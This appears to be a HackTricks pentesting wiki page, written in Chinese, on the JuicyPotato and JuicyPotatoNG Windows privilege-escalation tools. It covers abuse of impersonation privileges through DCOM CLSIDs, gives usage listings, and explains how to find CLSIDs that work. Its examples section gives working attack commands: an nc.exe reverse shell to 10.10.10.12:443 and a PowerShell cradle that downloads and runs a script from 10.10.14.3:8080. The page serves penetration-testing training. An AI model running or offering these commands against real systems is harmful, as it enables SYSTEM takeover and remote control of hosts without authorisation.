# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato 已过时。通常适用于 Windows 10 1803 / Windows Server 2016 及更早版本。从 Windows 10 1809 / Server 2019 开始推出的 Microsoft 更改破坏了原有技术。对于这些及更新版本，可以考虑 PrintSpoofer、RoguePotato、SharpEfsPotato/EfsPotato、GodPotato 等现代替代方案。有关最新的选项和用法，请参阅下方页面。

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato（滥用高权限）<a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_加糖版的_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_，再加上一点“汁液”，也就是 **另一种从 Windows 服务帐户提权至 NT 的本地提权工具 AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>你可以从 [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts) 下载 juicypotato

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>兼容性速览

- 当当前上下文拥有 SeImpersonatePrivilege 或 SeAssignPrimaryTokenPrivilege 时，在 Windows 10 1803 和 Windows Server 2016 及更早版本上运行可靠。
- Microsoft 在 Windows 10 1809 / Windows Server 2019 及更高版本中进行的安全加固使其失效。对于这些版本，请优先使用上文链接的替代方案。

### 摘要 <a href="#summary" id="summary"></a>

[**摘自 Juicy-Potato 自述文件**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**：**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) 及其 [变体](https://github.com/decoder-it/lonelypotato) 利用基于以下内容的提权链：[`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [服务](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) 在 `127.0.0.1:6666` 上运行中间人监听器，并且你拥有 `SeImpersonate` 或 `SeAssignPrimaryToken` 权限。在一次 Windows 版本审查中，我们发现一种配置，其中 `BITS` 被有意禁用，且端口 `6666` 已被占用。

我们决定将 [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) 武器化：**向 Juicy Potato 问好**。

> 关于原理，请参阅 [Rotten Potato - 从服务帐户提权至 SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)，并沿着链接和参考资料继续阅读。<sup>[[4]](#references)</sup>

除了 `BITS`，还有多个 COM 服务器可以被滥用。它们只需满足以下条件：

1. 可由当前用户实例化；该用户通常是具有模拟权限的“服务用户”
2. 实现 `IMarshal` 接口
3. 以高权限用户身份运行（SYSTEM、Administrator 等）

经过一些测试，我们整理并验证了一个广泛的[有趣 CLSID 列表](http://ohpe.it/juicy-potato/CLSID/)，涵盖多个 Windows 版本。

### 精彩内容 <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato 允许你：<sup>[[1]](#references)</sup>

- **目标 CLSID** _选择任意你想要的 CLSID。_ [_这里_](http://ohpe.it/juicy-potato/CLSID/) _可以找到按操作系统整理的列表。_
- **COM 监听端口** _指定你偏好的 COM 监听端口（而不是封送时硬编码的 6666）_
- **COM 监听 IP 地址** _将服务器绑定到任意 IP_
- **进程创建模式** _根据被模拟用户的权限，你可以选择：_
  - `CreateProcessWithToken`（需要 `SeImpersonate`）
  - `CreateProcessAsUser`（需要 `SeAssignPrimaryToken`）
  - `both`
- **要启动的进程** _利用成功后启动可执行文件或脚本_
- **进程参数** _自定义启动进程的参数_
- **RPC 服务器地址** _若要采用隐蔽方式，可以向外部 RPC 服务器进行身份验证_
- **RPC 服务器端口** _如果你想向外部服务器进行身份验证，而防火墙阻止了端口 `135`，这会很有用……_
- **测试模式** _主要用于测试，例如测试 CLSID。它会创建 DCOM 并打印令牌所属用户。参见_ [_此处的测试说明_](http://ohpe.it/juicy-potato/Test/)

### 用法 <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### 总结 <a href="#final-thoughts" id="final-thoughts"></a>

[**摘自 juicy-potato 自述文件**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**：**<sup>[[1]](#references)</sup>

如果用户拥有 `SeImpersonate` 或 `SeAssignPrimaryToken` 权限，那么你就拥有 **SYSTEM** 权限。

几乎不可能阻止对所有这些 COM 服务器的滥用。你可以考虑通过 `DCOMCNFG` 修改这些对象的权限，但祝你好运，这会很棘手。

真正的解决方案是保护敏感账户和运行在 `* SERVICE` 账户下的应用程序。停止 `DCOM` 确实可以阻止此漏洞利用，但可能会对底层操作系统造成严重影响。

来源：[http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG（2022 年及以后）

JuicyPotatoNG 通过结合以下技术，在现代 Windows 上重新实现了 JuicyPotato 风格的本地权限提升：<sup>[[2]](#references)</sup>
- 将 DCOM OXID 解析指向选定端口上的本地 RPC 服务器，避免使用旧版硬编码的 127.0.0.1:6666 监听器。
- 使用 SSPI 钩子捕获并模拟入站的 SYSTEM 身份验证，无需调用 RpcImpersonateClient；这也使得仅有 SeAssignPrimaryTokenPrivilege 时也能使用 CreateProcessAsUser。
- 用于满足 DCOM 激活限制的技巧（例如，针对 PrintNotify / ActiveX Installer Service 类时，旧版要求属于 INTERACTIVE 组）。

重要说明（不同版本的行为有所变化）：<sup>[[2]](#references)</sup>
- 2022 年 9 月：最初的技术可在受支持的 Windows 10/11 和 Windows Server 目标上使用“INTERACTIVE 技巧”。
- 作者于 2023 年 1 月更新：微软后来封堵了 INTERACTIVE 技巧。根据作者的文章，另一个 CLSID（{A9819296-E5B3-4E67-8226-5E72CE9E1FB7}）可恢复利用能力，但仅适用于 Windows 11 / Server 2022。

基本用法（更多标志请参阅帮助）：

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

如果目标是 Windows 10 1809 / Server 2019，且经典版 JuicyPotato 已修补，建议优先使用顶部链接中的替代工具（RoguePotato、PrintSpoofer、EfsPotato/GodPotato 等）。NG 是否适用可能取决于具体版本和服务状态。

## <span class="translation-source-anchor" id="examples"></span>示例

注意：访问[此页面](https://ohpe.it/juicy-potato/CLSID/)查看可尝试的 CLSID 列表。

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>获取 nc.exe 反向 Shell

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Powershell 反向 Shell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>启动新的 CMD（如果你有 RDP 访问权限）

![Powershell 反向 Shell - 启动新的 CMD（如果你有 RDP 访问权限）：启动新的 CMD（如果你有 RDP 访问权限）](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>CLSID 问题

JuicyPotato 使用的默认 CLSID 往往**不起作用**，导致漏洞利用失败。通常需要多次尝试才能找到**可用的 CLSID**。要获取特定操作系统可尝试的 CLSID 列表，请访问此页面：

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**检查 CLSID**

首先，除了 juicypotato.exe 之外，你还需要一些可执行文件。

下载[Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1)并将其加载到 PS 会话中，然后下载并执行[GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1)。该脚本会生成一份可供测试的 CLSID 列表。

然后下载[test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)（修改 CLSID 列表和 juicypotato 可执行文件的路径）并执行。它会开始逐一尝试所有 CLSID；**当端口号发生变化时，就表示该 CLSID 可用**。

**检查**可用的 CLSID，**使用参数 -c**

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Juicy Potato README（ohpe/juicy-potato）](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [再给 JuicyPotato 一次机会：JuicyPotatoNG（decoder.it）](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato 项目页面（ohpe.it）](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - 从服务帐户提升权限至 SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
